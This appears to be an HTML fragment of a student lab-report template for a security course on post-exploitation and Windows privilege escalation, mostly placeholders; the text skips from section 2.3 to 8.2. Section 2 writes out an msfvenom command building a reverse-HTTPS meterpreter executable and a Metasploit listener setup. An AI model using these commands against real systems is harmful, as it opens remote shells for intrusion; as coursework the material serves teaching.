<html><body>
<!--StartFragment--><h1 id="sec335-lab-post-exploitation-and-local-privilege-escalation-operations" data-lfile-container="2799ac54-3f71-4f2e-a78d-2aa3dd642d20" data-pm-slice="1 3 []">SEC335 Lab: Post-Exploitation and Local Privilege Escalation Operations</h1><p><strong>Tester:</strong> Logan Savage <strong>Date:</strong> [DATE] <strong>Target Host:</strong> [HOSTNAME] (Windows 10 Pro) <strong>Attacker Host:</strong> Kali Linux ([KALI_IP]) <strong>Objective:</strong> Simulate initial access, enumeration, exfiltration, and local privilege escalation against a Windows 10 target, documenting methodology and detection posture throughout.</p><p>Created <time data-ts="&quot;2026-10-03&quot;" data-chip="date" class="ldoc-chip" data-atom="date" datetime="2026-10-03">Oct 3, 2026</time> by <span data-atom="mention" data-principal="u_TC1QemThXCbBMwQe6ObBXA" data-mention-id="u_TC1QemThXCbBMwQe6ObBXA" class="ldoc-mention">@e</span></p><hr><h2 id="1-executive-summary">1. Executive Summary</h2><blockquote><p>2–4 sentences: what you achieved (foothold → SYSTEM), the core vulnerability class exploited, and the overall risk/recommendation takeaway.</p></blockquote><p>[WRITE 2-4 SENTENCE SUMMARY]</p><hr><h2 id="2-phase-0-rat-development-15-pts">2. Phase 0 — RAT Development <em>(15 pts)</em></h2><p><strong>Objective:</strong> Create two RATs using <code spellcheck="false" autocorrect="off" autocapitalize="none">msfvenom</code>'s <code spellcheck="false" autocorrect="off" autocapitalize="none">reverse_https</code> meterpreter module (ports ≥ 12000) and configure a listener for Phase 1.</p><h3 id="21-payload-generation">2.1 Payload Generation</h3><pre spellcheck="false" autocorrect="off" autocapitalize="none"><code class="language-bash"># Run twice with different ports
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=&lt;YOUR_IP&gt; LPORT=&lt;YOUR_PORT&gt; -f exe -o payload.exe</code></pre><p></p><p>[SCREENSHOT: terminal output showing both payloads generated successfully]</p><h3 id="22-listener-configuration">2.2 Listener Configuration</h3><pre spellcheck="false" autocorrect="off" autocapitalize="none"><code>msfconsole
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_https
set LHOST YOUR_IP
set LPORT YOUR_PORT
exploit -j</code></pre><p>[SCREENSHOT: listener started and waiting]</p><h3 id="23-parameter-justifications">2.3 Parameter Justifications</h3>
Parameter | Value | Justification
-- | -- | --
Payload module | reverse_https | Blends with normal TLS traffic vs raw TCP
LHOST | 10.0.17.37 | Attacking Host IP Address
LPORT (RAT 1) | 12001 | Above 12000
LPORT (RAT 2) | 12002 | Above 12000

<p>[SCREENSHOT: Sysmon log retrieval / Event Viewer or <code spellcheck="false" autocorrect="off" autocapitalize="none">Get-WinEvent</code> output]</p><h3 id="82-detection-coverage-analysis">8.2 Detection Coverage Analysis</h3><p>[WHICH executions above would likely be flagged by standard rules, and which would likely evade detection — explain why]</p><h3 id="83-suggested-improvement">8.3 Suggested Improvement</h3><p>[ONE specific improvement to detection logic or a TTP change that would have reduced detection likelihood for a specific phase]</p><hr><h2 id="9-recommendations">9. Recommendations</h2><ol><li>[RECOMMENDATION]</li><li>[RECOMMENDATION]</li><li>[RECOMMENDATION]</li></ol><!--EndFragment-->
</body>
</html>